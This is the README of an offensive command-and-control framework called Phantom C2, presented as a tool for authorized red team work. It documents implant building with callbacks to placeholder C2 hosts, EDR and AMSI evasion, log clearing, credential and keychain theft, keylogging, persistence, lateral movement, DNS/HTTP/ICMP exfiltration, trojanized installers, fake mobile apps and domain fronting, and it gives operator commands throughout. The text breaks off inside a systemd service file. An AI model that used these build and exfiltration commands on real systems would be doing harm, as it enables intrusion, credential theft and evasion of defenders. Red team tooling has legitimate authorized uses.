# Phantom C2

```
                          ___
                     ____/   \____
                ____/    _   _    \____
           ____/   _____/ \_/ \_____   \____
      ____/  _____/   PHANTOM C2   \_____  \____
     /______/____________________________\______\
            \___        ✦        ___/
                \_______•_______/

     [::] Phantom C2 Framework — Red Team Operations
     [::] Stealth • Precision • Control
```

<p align="center">
  <strong>A modern Command & Control framework for authorized red team engagements</strong><br>
  <em>Inspired by the B-2 Spirit — invisible, precise, and lethal</em>
</p>

<p align="center">
  <a href="#features">Features</a> |
  <a href="#installation">Installation</a> |
  <a href="#usage">Usage</a> |
  <a href="#agent-capabilities">Agent Capabilities</a> |
  <a href="#payload-generation">Payloads</a> |
  <a href="#disclaimer">Disclaimer</a>
</p>

---

## Screenshots

### Dashboard — Agent Overview, Beacon Graph, Network Topology
![Dashboard](docs/screenshots/dash.jpg)

### Agent Management — Status, OS, IP, Interact
![Agents](docs/screenshots/dash1.jpg)

### Listener Management — HTTP/HTTPS/WebSocket, Presets, Create & Start
![Listeners](docs/screenshots/dash2.jpg)

### Terminal — .NET Assembly, Quick Actions, File Upload
![Terminal](docs/screenshots/dash4.jpg)

### Payload Generator — EXE, Stagers, Obfuscation Levels
![Payloads](docs/screenshots/dash5.jpg)

### Binary Backdoor & Persistence Generator
![Backdoor](docs/screenshots/dash6.jpg)

### Mobile App Builder (30+ Templates)
![App Templates](docs/assets/screenshot-app-templates.png)

### Mobile Payload Generation (Android + iOS)
![Mobile Payloads](docs/assets/screenshot-mobile-payloads.png)

### Mobile Agent Callback
![Mobile Callback](docs/assets/screenshot-mobile-callback.png)

### All Commands (35+)
![Help](docs/assets/screenshot-help.png)

### Agent Capabilities
![Agent Help](docs/assets/screenshot-agent-help.png)

### Web UI, Reports & Webhooks
![WebUI](docs/assets/screenshot-webui-report.png)

---

## Features

**Interface**
- **Dual interface** — choose CLI, Web UI, or both on startup
- **Operator authentication** — first-run setup + masked password login
- **Web UI dashboard** — 8 color themes (Phantom, Abyss, Neon, Blood, Toxic, Gold, Sunset, Light) with picker
- **CLI shell** — styled prompt with session recording and real-time event notifications
- **Keyboard shortcuts** — Alt+1-9 tab switching, `/` to focus terminal

**Communications**
- **HTTP/HTTPS/WS/WSS/DNS/TCP/SMB listeners** with malleable communication profiles
- **Encrypted comms** — RSA-2048 key exchange + AES-256-GCM with auto key rotation
- **4 malleable profiles** — Default, Microsoft 365, Cloudflare Workers, Redirector
- **SMB/TCP pivoting** — agent-to-agent relay for lateral access (TCP works cross-platform; SMB requires Windows)
- **Mobile endpoint** — `/api/v1/mobile/checkin` for Android/iOS callbacks
- **Listener presets** — save, load, one-click launch from CLI or Web UI
- **JA3 fingerprint randomization** — random cipher suites per connection to avoid TLS fingerprinting
- **User-Agent rotation** — 7 real browser UAs randomly selected per request
- **Traffic padding** — random-length data padding defeats traffic pattern analysis
- **Exponential backoff** — failed connections use 2^n retry to avoid flooding detection

**Evasion & Stealth**
- **AMSI bypass** — patches AmsiScanBuffer
- **ETW bypass** — patches EtwEventWrite
- **ntdll unhooking** — loads clean .text from disk
- **Process hollowing** — CreateProcess suspended + QueueUserAPC
- **Sleep encryption** — Ekko-style memory encryption during sleep (defeats BeaconEye, YARA)
- **Heap encryption during sleep** — XOR all busy heap blocks with a random key before sleeping, decrypt on wake; defeats heap scanners that scan for implant config strings
- **Early Bird APC injection** — inject shellcode into a suspended process before EDR DLL hooks initialise; shellcode executes when thread resumes, before any TLS callbacks
- **Indirect syscalls** — Halo's Gate SSN resolution to bypass EDR hooks
- **Parent PID spoofing** — spawn processes under explorer.exe/svchost.exe
- **Stack spoofing framework** — fake call stack during sleep
- **Timestomping** — modify file timestamps to match reference files
- **Log cleanup** — clear Windows event logs (Security, System, PowerShell) and Linux syslogs
- **Unhook ALL DLLs** — ntdll + kernel32 + kernelbase + advapi32 (not just ntdll)
- **Remove PE headers** — wipe MZ/PE signatures from memory (invisible to scanners)
- **Patch all ETW providers** — EtwEventWrite, EtwEventWriteEx, EtwEventWriteFull, EtwEventWriteTransfer, NtTraceEvent
- **BlockDLLs policy** — spawn processes that block EDR DLL injection (BLOCK_NON_MICROSOFT_BINARIES)
- **Module stomping** — overwrite legitimate DLL .text with implant code
- **Hardware breakpoint hooks** — debug register-based hooking (no code modification)
- **Advanced evasion init** — single command runs all bypass techniques at once
- **Self-cleanup** — removes binary and clears environment on kill/kill-date
- **Sandbox detection** — uptime, CPU, hostname, environment checks
- **Mobile evasion** — anti-emulator, anti-Frida, anti-debug, anti-AV (25+ packages)

**Execution**
- **In-memory BOF** — COFF parser (Windows), memfd_create (Linux), 55+ BOF catalog
- **.NET assembly execution** — in-memory via PowerShell reflection (Seatbelt, Rubeus, SharpHound, Certify, etc.)
- **Shellcode execution** — VirtualAlloc/mmap, zero disk footprint
- **Process injection** — CreateRemoteThread, Early Bird APC (`inject earlybird`), and thread hijacking (`inject hijack`, `inject hijack-enum`)
- **24 AD commands** — enumeration, Kerberoasting, DCSync, ADCS, lateral movement

**Initial Access**
- **Port scanner** — TCP port scan with service detection
- **Password spray** — SMB-based credential spraying
- **Network discovery** — ping sweep / nmap host discovery
- **SMB enumeration** — share listing and access checks
- **DNS enumeration** — A, MX, NS, TXT, SRV, SOA record queries
- **Web fingerprinting** — header analysis + common path discovery (robots.txt, .git, .env)
- **Vulnerability scan** — basic vuln assessment (open ports, SMB signing, common vulns)

**Post-Exploitation**
- **Token manipulation** — steal, make, revert, impersonate
- **Keylogger** — GetAsyncKeyState (Windows), xinput (Linux)
- **C2-tunneled SOCKS5 proxy** — runs on operator's machine, proxychains-compatible
- **Port forwarding** — forward local ports to remote targets through agents
- **Credential harvesting** — browser, WiFi, clipboard, SSH, RDP, vault
- **12 persistence methods** — registry, schtask, startup folder, WMI event (fileless), Windows service, logon script, COM hijack, cron, systemd, bashrc, profile, rc.local
- **Persistence management** — `persist list` to check installed, `persist remove` to clean all
- **Lateral movement** — wmiexec, winrm, psexec, ssh, pth, wmi-spawn, winrm-spawn
- **55+ BOF catalog** — AD enum, ADCS, credentials, kerberos, evasion, privesc, networking

**Data Exfiltration (12 methods)**
- **DNS exfil** — encode data as DNS subdomain queries (stealthy, bypasses firewalls)
- **HTTP exfil** — POST data to external server (fast)
- **ICMP exfil** — embed data in ping packets (no TCP/UDP required)
- **SMB exfil** — copy to network shares
- **Credential theft** — clipboard, browser passwords, WiFi keys, RDP saved creds, Windows vault
- **Key discovery** — SSH private keys, AWS/Azure/GCP/Kubernetes credentials, .env files
- **Data packaging** — compress directories for efficient exfiltration

**Payload Generation (26+ types)**
- **Agent binaries** — Windows EXE, Windows DLL (sideload/rundll32/regsvr32), Linux ELF, garble-obfuscated
- **Web shells** — ASPX, PHP, JSP (token-protected with 404 decoy)
- **Stagers** — PowerShell, Bash, Python, HTA, VBA macro
- **Mobile** — Android APK builder (30+ fake app templates), iOS MDM + phishing
- **Binary backdooring** — inject agent into any PE/ELF binary (like Sliver `backdoor`)
- **DLL sideloading** — proxy DLL for Teams, Slack, Chrome, VSCode, Firefox, PuTTY
- **LNK shortcut backdoor** — malicious shortcuts with real app icons
- **Installer wrapper** — trojanized setup that runs agent + real installer
- **Service DLL** — Windows service under svchost (auto-restart, survives reboot)
- **WMI event subscription** — fileless persistence (no files on disk)
- **Office template macro** — VBA in Normal.dotm (runs on every new document)
- **Registry/scheduled task/startup folder** — multiple persistence generators
- **Obfuscation options** — None, Strip+UPX (60% size reduction), or Garble from Web UI
- **Plugin system** — extensible plugins directory (.py, .sh, .ps1) with auto-discovery
- **Resumable file transfers** — 4MB chunked transfers with SHA-256 checksums
- **API key authentication** — generate keys for scripting/automation (X-API-Key header)

**Web UI (Full Feature Parity with CLI)**
- **8 color themes** — Phantom, Abyss, Neon, Blood, Toxic, Gold, Sunset, Light (picker in Settings)
- **Compact agent rows** — status dot, OS icon, host/user/IP/last-seen all in one line
- **Labeled sidebar icons** — all tabs with icons and labels
- **Dashboard** — real-time stats, beacon graphs, network topology, engagement timer
- **Agent management** — rename agents, delete dead agents, tag agents, compact row view
- **Listener management** — create, start/stop, save presets, one-click launch
- **Interactive terminal** — colored output, command history, quick-action buttons, OS-aware help
- **Payload generator** — listener/preset dropdown, obfuscation level, auto-download
- **Persistence backdoor generator** — 10 types with OPSEC risk indicator (🟢/🟡/🔴), OS badge, dynamic Target App field, listener auto-populate
- **Binary backdoor** — inject agent into any PE/ELF with icon preservation
- **.NET Assembly panel** — tabbed quick-args (Seatbelt / Rubeus / SharpHound / Other), one-click fill
- **Upload to Agent** — drag & drop file zone with size display, quick remote path buttons
- **Pivot Control** — SMB / TCP tab switcher with colour-coded start/stop
- **ExC2 Channels** — visual channel selector cards (Slack / Teams / Gist), API token field, status badge
- **File browser** — OS-adaptive (dir/ls), clickable folders, Up/Refresh navigation
- **Credential manager** — add/view/remove harvested credentials with type tagging
- **Loot viewer** — browse captured output by type (creds, files, screenshots, keylogs)
- **Pivot map** — glowing node graph with OS icons, network chips, and rich agent labels
- **IOC dashboard** — tracks files dropped, network connections, processes, persistence
- **Session replay** — replay any agent's full command history with timestamps
- **Command templates** — 6 built-in templates (Initial Enum, AD Enum, etc.) with one-click Run All
- **MITRE ATT&CK mapping** — 16 technique IDs mapped to Phantom commands
- **Auto-tasks** — configure commands to run automatically on new agent check-in
- **Operator audit log** — who sent what command to which agent
- **Engagement notes** — persistent notepad for documenting findings
- **Browser notifications** — push alerts on new agent check-in
- **Export data** — download full engagement data as JSON
- **SOCKS proxy** — start/stop C2-tunneled SOCKS from the terminal tab
- **Sleep/jitter control** — adjust beacon intervals from the Web UI
- **WorkingTime + KillDate** — schedule beaconing hours and agent self-destruct from the payload form
- **Diagnostics page** — one-click system health check (config, DB, network, listeners, build tools)
- **Redirector generator** — nginx/Apache/Cloudflare/Caddy/socat/iptables configs from the UI
- **Webhook config** — Slack/Discord URLs managed from Settings (server-side, persisted)
- **Multi-operator** — concurrent CLI + Web UI sessions

**Operations**
- **C2-tunneled SOCKS5** — proxychains-compatible pivoting through agents
- **Engagement timer** — elapsed time tracking in topbar
- **Engagement reporting** — Markdown + CSV with full activity timeline
- **Webhook notifications** — Slack/Discord alerts on events
- **Session recording** — every command logged for documentation
- **Built-in diagnostics** — `--doctor` flag checks 25+ system requirements
- **Redirector** — production Caddy Docker redirector with Let's Encrypt TLS, path-based C2 routing, decoy page, and access logging (see `deployments/redirector/`)
- **Docker deployment** — `docker-compose up -d` one-liner

---

## Installation

### Linux (Kali / Ubuntu / Debian)

```bash
# Step 1: Install Go (if not already installed)
sudo apt update
sudo apt install -y golang-go git make

# Verify Go version (1.25+ required)
go version

# Step 2: Clone the repository
git clone https://github.com/phantom-offensive/Phantom.git
cd Phantom

# Step 3: Install dependencies
go mod tidy

# Step 4: (Optional) Install garble for agent obfuscation
go install mvdan.cc/garble@latest

# Step 5: Generate RSA keypair (required for encrypted comms)
go run ./cmd/keygen -out configs/

# Step 6: (Optional) Generate TLS certificates for HTTPS listeners
bash scripts/generate_certs.sh

# Step 7: Build the server
make server

# Step 8: Start Phantom
./build/phantom-server --config configs/server.yaml --mode both
```

### Windows

```powershell
# Step 1: Install Go
# Download from https://go.dev/dl/ and run the installer
# Or use winget:
winget install GoLang.Go

# Restart your terminal after installing Go, then verify:
go version

# Step 2: Install Git (if not already installed)
winget install Git.Git

# Step 3: Clone the repository
git clone https://github.com/phantom-offensive/Phantom.git
cd Phantom

# Step 4: Install dependencies
go mod tidy

# Step 5: (Optional) Install garble for agent obfuscation
go install mvdan.cc/garble@latest

# Step 6: Generate RSA keypair
go run ./cmd/keygen -out configs/

# Step 7: Build the server
go build -ldflags "-s -w" -o build\phantom-server.exe ./cmd/server

# Step 8: Start Phantom
.\build\phantom-server.exe --config configs\server.yaml --mode both
```

### Quick Install (One-liner)

**Linux:**
```bash
git clone https://github.com/phantom-offensive/Phantom.git && cd Phantom && go mod tidy && go run ./cmd/keygen -out configs/ && make server && ./build/phantom-server --config configs/server.yaml --mode both
```

**Windows (PowerShell):**
```powershell
git clone https://github.com/phantom-offensive/Phantom.git; cd Phantom; go mod tidy; go run ./cmd/keygen -out configs/; go build -ldflags "-s -w" -o build\phantom-server.exe ./cmd/server; .\build\phantom-server.exe --config configs\server.yaml --mode both
```

### Docker (Recommended)

```bash
git clone https://github.com/phantom-offensive/Phantom.git
cd Phantom
docker-compose up -d
docker attach phantom-c2
```

Exposes: HTTP (8080), HTTPS (443), DNS (53), Web UI (3000)

On first launch the container drops into **First-Time Setup** to create an
operator account (username + password, min 6 chars). If the screen looks blank
after `docker attach`, press **Enter** once to redraw the prompt. Detach with
`Ctrl-P Ctrl-Q` — do **not** press `Ctrl-C`, which stops the container. Or skip
the CLI entirely and use the Web UI at http://localhost:3000.

**Troubleshooting**

- `load private key: x509: ...` on startup — the server RSA key is in the wrong
  PEM format. The loader accepts both PKCS#1 and PKCS#8, but if you built an
  older image, regenerate: `docker exec phantom-c2 openssl rsa -traditional -in configs/server.key -out configs/server.key && docker restart phantom-c2`.
- `Could not resolve host: github.com` during build — Docker DNS is broken.
  Add `{"dns": ["8.8.8.8","1.1.1.1"]}` to `/etc/docker/daemon.json` and
  `sudo systemctl restart docker`.
- `authentication failed` in the CLI — a partial operator account exists. Reset
  it: `docker exec phantom-c2 rm -f /phantom/configs/.phantom_creds && docker restart phantom-c2`, then redo First-Time Setup.

---

## Usage

### Starting the Server

```bash
./build/phantom-server --config configs/server.yaml --mode both
```

Modes: `--mode both` (CLI + Web UI, recommended), `--mode web` (Web UI only), or
`--mode cli` (CLI only). Add `--headless` to skip the operator login prompt for
background/daemon starts.

You will see:

```
    ___  __  __   ___   _  __ ______ ____   __  ___
   / _ \/ / / /  / _ | / |/ //_  __// __ \ /  |/  /
  / ___/ /_/ /  / __ |/    /  / /  / /_/ // /|_/ /
 /_/   \____/  /_/ |_/_/|_/  /_/   \____//_/  /_/

  [::] Phantom C2 Framework — Red Team Operations
  [::] Version: 1.0.2

  [*] Loading configuration from configs/server.yaml
  [*] Initializing server...
  [+] Listener 'fallback-http' started on 0.0.0.0:8080 (http)
  [+] Phantom C2 server ready
  [*] Type 'help' for available commands

  phantom >
```

### Global Commands

```
  phantom > help

  Phantom C2 — Commands
  ─────────────────────────────────────────

  agents                         List all connected agents
  interact <name|id>             Interact with an agent
  listeners [start|stop] <name>  Manage listeners
  tasks [agent]                  View task history
  generate <type> [url]          Build agent or generate payload
  remove <name|id>               Remove a dead agent
  loot [agent]                   View captured loot
  events                         View event log
  doctor                         Run system diagnostics
  version                        Show version
  report <md|csv|all>            Generate engagement report
  webui                          Show Web UI URL
  webhook <type> <url>           Configure Slack/Discord notifications
  redirector <domain> <ip>       Generate redirector configs
  exchannel <type> ...           Manage External C2 channels
  clear                          Clear screen
  help                           Show this help
  exit                           Shutdown and exit
```

### Interacting with Agents

```
  phantom > agents
  ┌──────────┬───────────────┬─────────┬──────────┬───────┬─────────────┬──────────┬──────────┬────────┐
  │    ID    │     Name      │   OS    │ Hostname │ User  │     IP      │  Sleep   │ Last Seen│ Status │
  ├──────────┼───────────────┼─────────┼──────────┼───────┼─────────────┼──────────┼──────────┼────────┤
  │ a3f2e8c1 │ silent-falcon │ windows │ DC-PROD  │ admin │ 10.0.1.42   │ 10s/20%  │ 2s ago   │ active │
  │ b7d4f091 │ dark-raven    │ linux   │ web-01   │ root  │ 10.0.1.100  │ 10s/20%  │ 5s ago   │ active │
  └──────────┴───────────────┴─────────┴──────────┴───────┴─────────────┴──────────┴──────────┴────────┘

  phantom > interact silent-falcon
  [+] Interacting with silent-falcon (admin@DC-PROD)

  phantom [silent-falcon] > shell whoami
  [+] Task queued (ID: a3f2e8c1) — waiting for agent check-in...
  [+] Result:
      dc-prod\admin

  phantom [silent-falcon] > ad-help
  (shows all 24 AD commands)

  phantom [silent-falcon] > ad-enum-users
  phantom [silent-falcon] > ad-kerberoast
  phantom [silent-falcon] > screenshot
  phantom [silent-falcon] > persist registry
  phantom [silent-falcon] > back
```

### Agent Commands (inside `interact` session)

| Command | Description |
|---------|-------------|
| `shell <command>` | Execute shell command (cmd.exe / /bin/sh) |
| `upload <local> <remote>` | Upload file to agent |
| `download <remote>` | Download file from agent |
| `screenshot` | Capture screenshot |
| `ps` | List running processes |
| `sysinfo` | Get system information |
| `sleep <sec> [jitter%]` | Change sleep interval |
| `cd <path>` | Change working directory |
| `bof <file> [args]` | Execute Beacon Object File (in-memory) |
| `shellcode <file>` | Execute raw shellcode in-memory |
| `inject <pid> <file>` | Inject shellcode into remote process (CreateRemoteThread) |
| `inject earlybird <file>` | Inject via Early Bird APC (pre-EDR-hook, OPSEC-safe) |
| `inject hijack <file>` | Thread hijack a suspended process's main thread (no remote thread) |
| `inject hijack-enum <process> <file>` | Thread hijack an existing process via thread enumeration |
| `ad-*` | Active Directory commands (type `ad-help`) |
| `token <cmd>` | Token manipulation (steal/make/revert/impersonate) |
| `keylog <seconds>` | Start keylogger |
| `creds <target>` | Credential harvesting (browser/wifi/clipboard/ssh) |
| `socks start [port]` | Start C2-tunneled SOCKS5 proxy |
| `portfwd <local> <remote>` | Port forwarding through agent |
| `evasion` | Run evasion (AMSI/ETW/ntdll unhook) |
| `evasion timestomp <f> <r>` | Match file timestamps |
| `evasion clearlogs` | Clear Windows/Linux event logs |
| `persist <method>` | Install persistence (see below) |
| `persist list` | Show installed persistence |
| `persist remove` | Remove all persistence |
| `lateral <method> <args>` | Lateral movement (wmiexec/winrm/psexec/ssh/pth) |
| `pivot <cmd>` | SMB named pipe / TCP pivot relay |
| `kill` | Terminate the agent |
| `info` | Show agent details |
| `tasks` | Show task history |
| `back` | Return to main menu |

### Persistence Methods

| Method | Platform | Description |
|--------|----------|-------------|
| `registry` | Windows | HKCU Run key (no admin needed) |
| `schtask` | Windows | Scheduled task on logon |
| `startup` | Windows | Copy to Startup folder |
| `wmi` | Windows | WMI event subscription (fileless) |
| `winservice` | Windows | Windows service as SYSTEM |
| `logonscript` | Windows | UserInitMprLogonScript (before Explorer) |
| `comhijack` | Windows | COM object hijack (loads with Explorer) |
| `cron` | Linux | Cron job every 5 minutes |
| `service` | Linux | Systemd user service (auto-restart) |
| `bashrc` | Linux | .bashrc backdoor |
| `profile` | Linux | .profile backdoor (login shells) |
| `rc.local` | Linux | /etc/rc.local boot script (root required) |

### Lateral Movement

```
lateral wmiexec <target> <user> <pass> <command>
lateral winrm <target> <user> <pass> <command>
lateral psexec <target> <user> <pass> <command>
lateral ssh <target> <user> <pass> <command>
lateral pth <target> <user> <ntlm_hash> <command>
lateral wmi-spawn <target> <user> <pass> <stager_url>
lateral winrm-spawn <target> <user> <pass> <stager_url>
```

---

## Agent Capabilities

| Capability | Windows | Linux | macOS |
|-----------|---------|-------|-------|
| Shell Execution | cmd.exe | /bin/sh | /bin/sh |
| File Upload/Download | Yes (resumable chunks) | Yes (resumable chunks) | Yes (resumable chunks) |
| Screenshot | PowerShell GDI | import/scrot/xwd | screencapture |
| Process List | tasklist | ps aux | ps aux |
| System Info | Full | Full | Full |
| Persistence | 7 methods (registry, schtask, startup, WMI, service, logon, COM) | 5 methods (cron, systemd, bashrc, profile, rc.local) | 2 methods (LaunchAgent plist, cron) |
| BOF Execution | In-memory COFF loader (55+ catalog) | memfd_create | N/A |
| .NET Assembly | In-memory via reflection | N/A | N/A |
| Shellcode Execution | VirtualAlloc + CreateThread | mmap RWX | mmap RWX |
| Process Injection | CreateRemoteThread / Early Bird APC / Thread Hijacking | N/A | N/A |
| Sandbox Detection | Yes | Yes | Yes (Frida, lldb, Instruments.app) |
| Lateral Movement | wmiexec, winrm, psexec, pth | ssh | ssh |
| Credential Harvest | browser, WiFi, clipboard, SSH, RDP, vault | ssh-keys, cloud-keys | Keychain, WiFi, browser, SSH, AWS, history |
| Exfiltration | DNS, HTTP, ICMP, SMB, clipboard, browser, WiFi, vault | DNS, HTTP, ICMP, ssh-keys, cloud-keys | DNS, HTTP, ICMP, keychain, ssh-keys, cloud-keys |
| Initial Access | portscan, spray, enum-smb, enum-web, vuln-scan | portscan, enum-dns, netdiscover | portscan, enum-dns, netdiscover |

### Active Directory Commands (24 total)

**Enumeration:** `ad-enum-domain`, `ad-enum-users`, `ad-enum-groups`, `ad-enum-computers`, `ad-enum-shares`, `ad-enum-spns`, `ad-enum-gpo`, `ad-enum-trusts`, `ad-enum-admins`, `ad-enum-asrep`, `ad-enum-delegation`, `ad-enum-laps`

**Attacks:** `ad-kerberoast`, `ad-asreproast`, `ad-dcsync`

**Credential Access:** `ad-dump-sam`, `ad-dump-lsa`, `ad-dump-tickets`

**Lateral Movement:** `ad-psexec`, `ad-wmi`, `ad-winrm`, `ad-pass-the-hash`

**ADCS (Certificate Abuse):** `ad-adcs-enum`, `ad-adcs-request`

```
ad-adcs-enum                              Enumerate certificate templates, flag ESC1-ESC8 misconfigs
ad-adcs-request <template> <upn>          Request cert with SAN override (ESC1 priv-esc)
  Example: ad-adcs-request UserAuthentication administrator@corp.local
  Output:  phantom_cert.pfx (password: phantom123)
  Use with: Rubeus.exe asktgt /user:administrator /certificate:phantom_cert.pfx /password:phantom123
```

### Exfiltration Commands

```
exfil dns <file> <domain>        DNS subdomain tunneling (stealthy)
exfil http <file> <url>          HTTP POST exfil (fast)
exfil icmp <file> <target>       ICMP ping data embed (no TCP/UDP)
exfil smb <file> <share>         SMB file copy
exfil clipboard                  Steal clipboard
exfil browser                    Chrome/Firefox credential databases
exfil wifi                       Saved WiFi passwords
exfil rdp                        Saved RDP credentials
exfil vault                      Windows Credential Vault
exfil ssh-keys                   Find SSH private keys
exfil cloud-keys                 AWS/Azure/GCP/K8s credentials
exfil compress <dir> <output>    Compress directory for exfil
```

### .NET Assembly Execution

```
assembly Seatbelt.exe -group=all
assembly Rubeus.exe kerberoast
assembly SharpHound.exe -c All -d domain.local
assembly Certify.exe find /vulnerable
assembly inline <base64_data> [args]
assembly list
```

### Pivoting Commands

```
pivot start [pipe-name]     Start SMB named pipe relay (Windows only, default: msupdate)
pivot stop                  Stop SMB named pipe relay
pivot list                  Show active SMB relay

pivot tcp-start [addr]      Start TCP pivot relay — cross-platform (default: 0.0.0.0:4444)
pivot tcp-stop              Stop TCP pivot relay
pivot tcp-list              Show active TCP relay

# TCP pivot example: edge agent exposes port 5555, internal agents connect to it
pivot tcp-start 0.0.0.0:5555
# Internal agent (no internet): connects to edge:5555, sends data queued for C2 check-in
```

### Initial Access

```
initaccess portscan <target> <ports>       TCP port scanner
initaccess spray <target> <users> <pass>   Password spray
initaccess enum-smb <target>               SMB share enumeration
initaccess enum-dns <domain> <ns>          DNS record enumeration
initaccess enum-web <url>                  Web fingerprinting
initaccess vuln-scan <target>              Vulnerability assessment
initaccess netdiscover <cidr>              Host discovery
```

---

## Building Agents

### From the Phantom CLI

```
phantom > generate exe https://your-c2.com:443
[*] Building windows/amd64 agent...
[+] Agent built successfully!
  Output:      build/agents/phantom-agent_windows_amd64.exe
  Size:        6.4 MB
  Platform:    windows/amd64
  Listener:    https://your-c2.com:443
  Sleep:       10s / 20%

phantom > generate dll https://your-c2.com:443
[*] Building windows/amd64 DLL agent...
[*] Build mode: c-shared — sideloadable Windows DLL
[*] Exports: Start (rundll32), DllInstall (regsvr32 /i), DllRegisterServer (regsvr32)
[+] Agent built successfully!
  Output:      build/agents/phantom-agent_windows_amd64.dll
  Size:        6.6 MB

Execution methods:
  rundll32.exe phantom-agent_windows_amd64.dll,Start
  regsvr32 /s /i phantom-agent_windows_amd64.dll
  regsvr32 /s phantom-agent_windows_amd64.dll
```

### From Make

```bash
# Windows agent
make agent-windows LISTENER_URL=https://your-c2.com:443 SLEEP=10 JITTER=20

# Linux agent
make agent-linux LISTENER_URL=https://your-c2.com:443 SLEEP=10 JITTER=20

# macOS agent (darwin/amd64)
make agent-darwin LISTENER_URL=https://your-c2.com:443 SLEEP=10 JITTER=20

# Obfuscated (garble)
make agent-garble-windows LISTENER_URL=https://your-c2.com:443 SLEEP=10 JITTER=20

# Domain fronting — SNI goes to Cloudflare CDN, Host header routes to your Worker
make agent-windows LISTENER_URL=https://cdn.cloudflare.com:443 \
  FRONT_DOMAIN=cdn.cloudflare.com HOST_HEADER=your-c2-worker.workers.dev
```

### Make Targets Reference

```bash
make help                # Show all available targets
make server              # Build the server binary
make run                 # Build + start the server
make restart             # Kill running server, rebuild, and start fresh
make agent-windows       # Cross-compile Windows/amd64 agent
make agent-linux         # Cross-compile Linux/amd64 agent
make agent-darwin        # Cross-compile macOS/amd64 agent
make agent-garble-windows # Obfuscated Windows agent via garble
make agent-dll           # Cross-compile Windows DLL agent (rundll32/regsvr32/sideload)
make agent-shellcode     # Generate PIC shellcode (.bin) from Windows agent via Donut
make agent-all           # Build all agent variants (Windows + Linux + macOS + DLL + shellcode if donut installed)
make keygen              # Generate RSA keypair for server
make certs               # Generate self-signed TLS certificates
make deps                # Install dependencies (Go modules + garble)
make test                # Run all tests
make clean               # Remove all build artifacts
```

**Common workflow after code changes:**
```bash
# Restart the server with latest changes
make restart

# If you changed implant/agent code, rebuild the agent too
make agent-windows LISTENER_URL=http://YOUR-IP:8080
```

### Building Agents with Embedded RSA Key

For agents to communicate with the C2, the server's RSA public key must be embedded:

```bash
cd ~/phantom
SERVER_PUB_DER_B64=$(python3 -c "
import base64, re
with open('configs/server.pub','rb') as f: pem = f.read()
b64 = re.sub(r'-----[^-]+-----', '', pem.decode()).replace('\n','').strip()
print(base64.b64encode(base64.b64decode(b64)).decode())")

GOOS=linux GOARCH=amd64 CGO_ENABLED=0 go build -ldflags "-s -w \
  -X 'github.com/phantom-c2/phantom/internal/implant.ListenerURL=http://YOUR-IP:8080' \
  -X 'github.com/phantom-c2/phantom/internal/implant.SleepSeconds=5' \
  -X 'github.com/phantom-c2/phantom/internal/implant.JitterPercent=10' \
  -X 'github.com/phantom-c2/phantom/internal/implant.ServerPubKey=$SERVER_PUB_DER_B64'" \
  -o build/agents/phantom-agent_linux_amd64 ./cmd/agent
```

### macOS Agent Capabilities

The darwin agent (`cmd/agent-darwin`) targets macOS and includes:

| Capability | Details |
|---|---|
| **Persistence** | LaunchAgent plist (`~/Library/LaunchAgents/com.apple.systemupdated.plist`) runs on login with `KeepAlive`, no admin needed. Cron fallback also supported. |
| **Credential Harvest** | Keychain (internet + generic passwords), WiFi passwords via `security`, Chrome Login Data (sqlite3), SSH private keys, AWS credentials, shell history grep |
| **Sandbox Detection** | Checks for Frida, Instruments.app, lldb; `DYLD_INSERT_LIBRARIES` injection env vars; low CPU count; known sandbox hostnames |
| **Log Clearing** | Wipes `~/Library/Logs`, ASL logs, shell history (bash + zsh), system unified log |
| **Shell execution** | `/bin/sh` (same as Linux path in `shell.go`) |

**Persistence commands (on a macOS agent):**
```
persist launchagent   # Install LaunchAgent plist (login persistence, no admin)
persist cron          # Cron @reboot fallback
persist list          # List active persistence
persist remove        # Remove all installed persistence
```

**macOS-specific creds commands:**
```
creds keychain        # Dump Keychain internet + generic passwords
creds wifi            # WiFi passwords via security command
creds all             # Full macOS harvest (keychain, wifi, ssh, browser, aws, history)
```

### Proxy-Aware Agents (Corporate Networks)

Agents automatically detect and route through the system proxy — no configuration needed.

- **Windows** — reads proxy via `HTTP_PROXY`/`HTTPS_PROXY` env vars and falls back to Windows registry (IE/WinHTTP proxy settings), so agents work through Zscaler and BlueCoat transparent proxies without modification
- **Linux/macOS** — reads `HTTP_PROXY`, `HTTPS_PROXY`, `NO_PROXY` environment variables

If the proxy is set at the OS level (e.g., by a GPO or MDM), the agent picks it up automatically. No extra build flags needed.

### Domain Fronting

Route agent traffic through a trusted CDN to bypass network-layer inspection. The TLS SNI goes to a CDN host defenders trust (e.g., `cdn.cloudflare.com`) while the HTTP `Host` header routes to your actual C2 origin.

```bash
# Build a domain-fronted agent pointing at a Cloudflare Worker
make agent-windows \
  LISTENER_URL=https://cdn.cloudflare.com:443 \
  FRONT_DOMAIN=cdn.cloudflare.com \
  HOST_HEADER=your-c2-worker.workers.dev

# Same for Linux
make agent-linux \
  LISTENER_URL=https://cdn.cloudflare.com:443 \
  FRONT_DOMAIN=cdn.cloudflare.com \
  HOST_HEADER=your-c2-worker.workers.dev
```

**How it works:**
1. Agent connects to `cdn.cloudflare.com:443` — TLS SNI = `cdn.cloudflare.com` (CDN's real cert is verified)
2. HTTP `Host: your-c2-worker.workers.dev` — Cloudflare routes the request to your Worker
3. Network inspection tools see a connection to a trusted Cloudflare IP — not your C2

The profile YAML also supports `front_domain` and `host_header` fields for server-side documentation — see `configs/profiles/cloudflare.yaml` for an annotated example.

---

## HTTPS Redirector Deployment

Route agent callbacks through a legitimate domain with a trusted TLS certificate. Agents call your domain on 443 — Caddy forwards only C2 paths to your listener, everything else returns a convincing decoy page.

```
Agent → https://www.yourdomain.com:443 → Caddy → C2 listener (127.0.0.1:8080)
```

### Quick Start

```bash
cd deployments/redirector

# Set your domain (never commit this file)
echo "C2_DOMAIN=yourdomain.com" > .env

# Start (Caddy auto-obtains Let's Encrypt cert)
docker compose up -d

# Watch live agent traffic
docker logs phantom-redirector -f 2>&1 | grep '"request"' | jq '{ip: .request.remote_ip, uri: .request.uri, status: .status}'
```

**Requirements:**
- Domain A record pointing at your server's public IP
- Ports 80 + 443 open inbound (80 for Let's Encrypt HTTP-01 challenge)
- Docker + docker compose

**C2 paths proxied:** `/api/v1/*`, `/cdn-cgi/*`, `/common/oauth2/*`, `/app/*`

**Auto-restart:** Caddy uses `restart: unless-stopped` — survives reboots automatically.

**Phantom C2 server auto-start (systemd):**

```bash
sudo tee /etc/systemd/system/phantom-server.service > /dev/null << 'EOF'
[Unit]
Description=Phantom C2 Server
After=network.target

[Service]
Type=simple
User=YOUR_USER
WorkingDirectory=/path/to/phantom
